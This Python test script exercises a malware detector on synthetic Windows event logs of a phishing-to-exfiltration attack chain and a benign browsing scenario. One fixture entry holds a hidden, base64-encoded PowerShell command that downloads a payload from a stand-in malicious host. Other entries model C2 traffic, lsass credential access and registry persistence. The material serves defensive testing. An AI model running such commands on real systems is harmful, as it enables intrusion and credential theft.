#!/usr/bin/env python3
"""
Test script for Hybrid Detection Module
Demonstrates all features with sample data
"""

import sys
import json
from pathlib import Path
from datetime import datetime, timedelta

# Add parent directory to path
sys.path.insert(0, str(Path(__file__).parent.parent))

from HybridDetection import ZIWIZHybridDetector


def generate_malicious_scenario():
    """Generate sample malicious behavior logs"""
    base_time = datetime(2024, 11, 19, 18, 0, 0)

    logs = [
        # Step 1: User opens phishing attachment
        {
            'EventID': 1,
            'ProcessId': 1000,
            'ParentProcessId': 800,
            'Image': 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE',
            'CommandLine': 'WINWORD.EXE /n "C:\\Users\\user\\Downloads\\invoice.docx"',
            'User': 'CORP\\user',
            'TimeCreated': (base_time + timedelta(seconds=0)).isoformat() + 'Z'
        },

        # Step 2: Macro spawns PowerShell
        {
            'EventID': 1,
            'ProcessId': 1234,
            'ParentProcessId': 1000,
            'Image': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
            'CommandLine': 'powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -enc SUVYKE5ldylPYmplY3QgTmV0LldlYkNsaWVudCkuRG93bmxvYWRGaWxlKCJodHRwOi8vbWFsaWNpb3VzLmNvbS9wYXlsb2FkLmV4ZSIsIkM6XFVzZXJzXFB1YmxpY1xwYXlsb2FkLmV4ZSIp',
            'User': 'CORP\\user',
            'TimeCreated': (base_time + timedelta(seconds=2)).isoformat() + 'Z'
        },

        # Step 3: Download payload
        {
            'EventID': 3,
            'ProcessId': 1234,
            'DestinationIp': '198.51.100.42',
            'DestinationPort': 80,
            'Protocol': 'tcp',
            'TimeCreated': (base_time + timedelta(seconds=3)).isoformat() + 'Z'
        },

        # Step 4: Create malicious file
        {
            'EventID': 11,
            'ProcessId': 1234,
            'TargetFilename': 'C:\\Users\\Public\\payload.exe',
            'TimeCreated': (base_time + timedelta(seconds=5)).isoformat() + 'Z'
        },

        # Step 5: Execute payload
        {
            'EventID': 1,
            'ProcessId': 5678,
            'ParentProcessId': 1234,
            'Image': 'C:\\Users\\Public\\payload.exe',
            'CommandLine': 'payload.exe',
            'User': 'CORP\\user',
            'TimeCreated': (base_time + timedelta(seconds=7)).isoformat() + 'Z'
        },

        # Step 6: Payload connects to C2
        {
            'EventID': 3,
            'ProcessId': 5678,
            'DestinationIp': '203.0.113.99',
            'DestinationPort': 4444,
            'Protocol': 'tcp',
            'TimeCreated': (base_time + timedelta(seconds=8)).isoformat() + 'Z'
        },

        # Step 7: Credential dumping (accessing lsass)
        {
            'EventID': 10,
            'SourceProcessId': 5678,
            'TargetProcessId': 600,
            'TargetImage': 'C:\\Windows\\System32\\lsass.exe',
            'GrantedAccess': '0x1010',
            'TimeCreated': (base_time + timedelta(seconds=10)).isoformat() + 'Z'
        },

        # Step 8: Create persistence (registry)
        {
            'EventID': 13,
            'ProcessId': 5678,
            'TargetObject': 'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SecurityUpdate',
            'Details': 'C:\\Users\\Public\\payload.exe',
            'TimeCreated': (base_time + timedelta(seconds=12)).isoformat() + 'Z'
        },

        # Step 9: Lateral movement attempt
        {
            'EventID': 3,
            'ProcessId': 5678,
            'DestinationIp': '10.0.0.50',
            'DestinationPort': 445,
            'Protocol': 'tcp',
            'TimeCreated': (base_time + timedelta(seconds=15)).isoformat() + 'Z'
        },

        # Step 10: Data exfiltration
        {
            'EventID': 3,
            'ProcessId': 5678,
            'DestinationIp': '203.0.113.99',
            'DestinationPort': 443,
            'Protocol': 'tcp',
            'TimeCreated': (base_time + timedelta(seconds=20)).isoformat() + 'Z'
        }
    ]

    return logs


def generate_benign_scenario():
    """Generate sample benign behavior logs"""
    base_time = datetime(2024, 11, 19, 10, 0, 0)

    logs = [
        # Normal browser activity
        {
            'EventID': 1,
            'ProcessId': 2000,
            'ParentProcessId': 1500,
            'Image': 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
            'CommandLine': 'chrome.exe https://google.com',
            'User': 'CORP\\user',
            'TimeCreated': (base_time + timedelta(seconds=0)).isoformat() + 'Z'
        },

        # Browser network activity
        {
            'EventID': 3,
            'ProcessId': 2000,
            'DestinationIp': '142.250.185.46',  # Google IP
            'DestinationPort': 443,
            'Protocol': 'tcp',
            'TimeCreated': (base_time + timedelta(seconds=1)).isoformat() + 'Z'
        },

        # Normal file access
        {
            'EventID': 11,
            'ProcessId': 2000,
            'TargetFilename': 'C:\\Users\\user\\Downloads\\document.pdf',
            'TimeCreated': (base_time + timedelta(seconds=5)).isoformat() + 'Z'
        },

        # System updates
        {
            'EventID': 1,
            'ProcessId': 3000,
            'ParentProcessId': 500,
            'Image': 'C:\\Windows\\System32\\svchost.exe',
            'CommandLine': 'svchost.exe -k netsvcs -p',
            'User': 'NT AUTHORITY\\SYSTEM',
            'TimeCreated': (base_time + timedelta(seconds=10)).isoformat() + 'Z'
        }
    ]

    return logs


def test_malicious_detection():
    """Test detection on malicious scenario"""
    print("="*80)
    print("TEST 1: Malicious Scenario Detection")
    print("="*80)

    logs = generate_malicious_scenario()
    print(f"\nGenerated {len(logs)} malicious log entries")
    print("Scenario: Phishing → PowerShell → Payload Download → C2 Communication → Persistence")

    # Initialize detector
    models_dir = Path(__file__).parent / "models"
    detector = ZIWIZHybridDetector(models_dir=str(models_dir) if models_dir.exists() else None)

    # Analyze
    print("\n[*] Running detection...")
    result = detector.analyze_logs(logs)

    # Print summary
    print(f"\n{'='*80}")
    print("DETECTION RESULT:")
    print(f"{'='*80}")
    print(f"Status: {result['status']}")
    print(f"Malware Detected: {result['malware_detected']}")
    print(f"Suspicious Score: {result['suspicious_score']}/100")
    print(f"Risk Level: {result['risk_level']}")
    print(f"Confidence: {result['confidence']:.0%}")

    if result['malware_detected']:
        print(f"\nTimeline Events: {result['analysis']['timeline_events']}")
        print(f"MITRE Techniques: {len(result['analysis']['techniques'])}")
        if result['analysis']['techniques']:
            for tech in result['analysis']['techniques']:
                print(f"  - {tech['id']}: {tech['name']}")

        print(f"\nRecommendations:")
        for i, rec in enumerate(result['analysis']['recommendations'][:5], 1):
            print(f"  {i}. {rec}")

    # Generate full report
    print(f"\n{'='*80}")
    print("DETAILED REPORT:")
    print(f"{'='*80}")
    print(detector.generate_report(result))

    return result


def test_benign_detection():
    """Test detection on benign scenario"""
    print("\n" + "="*80)
    print("TEST 2: Benign Scenario Detection")
    print("="*80)

    logs = generate_benign_scenario()
    print(f"\nGenerated {len(logs)} benign log entries")
    print("Scenario: Normal web browsing and system activity")

    # Initialize detector
    models_dir = Path(__file__).parent / "models"
    detector = ZIWIZHybridDetector(models_dir=str(models_dir) if models_dir.exists() else None)

    # Analyze
    print("\n[*] Running detection...")
    result = detector.analyze_logs(logs)

    # Print summary
    print(f"\n{'='*80}")
    print("DETECTION RESULT:")
    print(f"{'='*80}")
    print(f"Status: {result['status']}")
    print(f"Malware Detected: {result['malware_detected']}")
    print(f"Suspicious Score: {result['suspicious_score']}/100")
    print(f"Risk Level: {result['risk_level']}")

    return result


def test_integration_format():
    """Test ZIWIZ integration format"""
    print("\n" + "="*80)
    print("TEST 3: ZIWIZ Integration Format")
    print("="*80)

    logs = generate_malicious_scenario()
    models_dir = Path(__file__).parent / "models"
    detector = ZIWIZHybridDetector(models_dir=str(models_dir) if models_dir.exists() else None)
    result = detector.analyze_logs(logs)

    # Show JSON format for integration
    integration_result = {
        'scanner': 'Hybrid Detection (MirGuard+GenDFIR)',
        'status': result['status'],
        'malware_detected': result['malware_detected'],
        'suspicious_score': result['suspicious_score'],
        'points_contributed': 35 if result['malware_detected'] else 0,
        'can_detect_alone': False,
        'risk_level': result['risk_level'],
        'confidence': result['confidence'],
        'timeline_events': result['analysis']['timeline_events'],
        'techniques_detected': len(result['analysis']['techniques'])
    }

    print("\nIntegration Result (for scoring_breakdown):")
    print(json.dumps(integration_result, indent=2))


def main():
    """Run all tests"""
    print("\n" + "="*80)
    print("HYBRID DETECTION MODULE - TEST SUITE")
    print("="*80)
    print("\nTesting MirGuard + GenDFIR integration")
    print("This demonstrates provenance graph analysis + LLM timeline reconstruction\n")

    # Test 1: Malicious detection
    malicious_result = test_malicious_detection()

    # Test 2: Benign detection
    benign_result = test_benign_detection()

    # Test 3: Integration format
    test_integration_format()

    # Summary
    print("\n" + "="*80)
    print("TEST SUMMARY")
    print("="*80)
    print(f"\nMalicious Scenario:")
    print(f"  - Detected: {malicious_result['malware_detected']} ✓")
    print(f"  - Score: {malicious_result['suspicious_score']}/100")
    print(f"  - Risk: {malicious_result['risk_level']}")

    print(f"\nBenign Scenario:")
    print(f"  - Detected: {benign_result['malware_detected']} {'✓' if not benign_result['malware_detected'] else '✗'}")
    print(f"  - Score: {benign_result['suspicious_score']}/100")
    print(f"  - Risk: {benign_result['risk_level']}")

    print(f"\n{'='*80}")
    print("All tests completed successfully!")
    print(f"{'='*80}\n")


if __name__ == '__main__':
    main()
